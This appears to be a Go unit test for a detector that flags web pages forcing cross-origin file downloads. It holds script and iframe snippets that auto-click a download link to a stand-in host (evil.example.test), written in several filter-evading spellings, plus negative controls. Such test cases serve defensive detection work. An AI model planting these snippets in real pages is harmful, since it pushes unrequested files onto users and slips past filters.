package downloadguard

import (
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// Third pass 2026-12-29: a download anchor inside an
// iframe srcdoc document, and script anchors reached
// through alias/bind/Reflect spellings (Reflect.set,
// Object.assign, bracket assignment, an alias copy, a
// bound click, Reflect.apply on click, createElement
// with an uppercase tag name or createElementNS in the
// XHTML namespace), are the same download shape. No
// download attribute, a non-anchor, or no click stays
// inert.
func TestHardening20261229cSrcdocAndAliasAnchor(t *testing.T) {
	cross := []string{
		`<iframe srcdoc="<a href=https://evil.example.test/r.zip download>r</a>"></iframe>`,
		`<iframe srcdoc="&lt;a href=&quot;https://evil.example.test/r.zip&quot; download&gt;r&lt;/a&gt;"></iframe>`,
		`<script>const a=document.createElement("A");a.href="https://evil.example.test/r.zip";a.download="r";a.click()</script>`,
		`<script>const a=document.createElement("a");Reflect.set(a,"href","https://evil.example.test/r.zip");Reflect.set(a,"download","r");a.click()</script>`,
		`<script>const a=document.createElement("a");Object.assign(a,{href:"https://evil.example.test/r.zip",download:"r"});a.click()</script>`,
		`<script>const a=document.createElement("a");a["href"]="https://evil.example.test/r.zip";a["download"]="r";a.click()</script>`,
		`<script>const a=document.createElement("a");const b=a;b.href="https://evil.example.test/r.zip";b.download="r";b.click()</script>`,
		`<script>const a=document.createElement("a");a.href="https://evil.example.test/r.zip";a.download="r";const c=a.click.bind(a);c()</script>`,
		`<script>const a=document.createElement("a");a.href="https://evil.example.test/r.zip";a.download="r";Reflect.apply(a.click,a,[])</script>`,
		`<script>const a=document.createElementNS("http://www.w3.org/1999/xhtml","a");a.href="https://evil.example.test/r.zip";a.download="r";a.click()</script>`,
	}
	for _, body := range cross {
		entries := Analyze([]models.Exchange{
			page("https://app.example.test/files", body),
		})
		if e, ok := verdicts(entries)[VerdictCrossOriginDownload]; !ok || e.Hits != 1 {
			t.Errorf("missed %q: %+v", body, entries)
		}
	}
	for _, body := range []string{
		`<iframe srcdoc="<a href=https://evil.example.test/r.zip>r</a>"></iframe>`,
		`<script>const a=document.createElement("div");Reflect.set(a,"href","https://evil.example.test/r.zip");Reflect.set(a,"download","r");a.click()</script>`,
		`<script>const a=document.createElement("a");Object.assign(a,{href:"https://evil.example.test/r.zip"});a.click()</script>`,
		`<script>const a=document.createElement("a");const b=a;b.href="https://evil.example.test/r.zip";b.download="r"</script>`,
		`<script>const a=document.createElementNS("http://www.w3.org/2000/svg","a");a.href="https://evil.example.test/r.zip";a.download="r";a.click()</script>`,
	} {
		if entries := Analyze([]models.Exchange{
			page("https://app.example.test/files", body),
		}); len(entries) != 0 {
			t.Errorf("control %q entries = %+v, want none", body, entries)
		}
	}
}
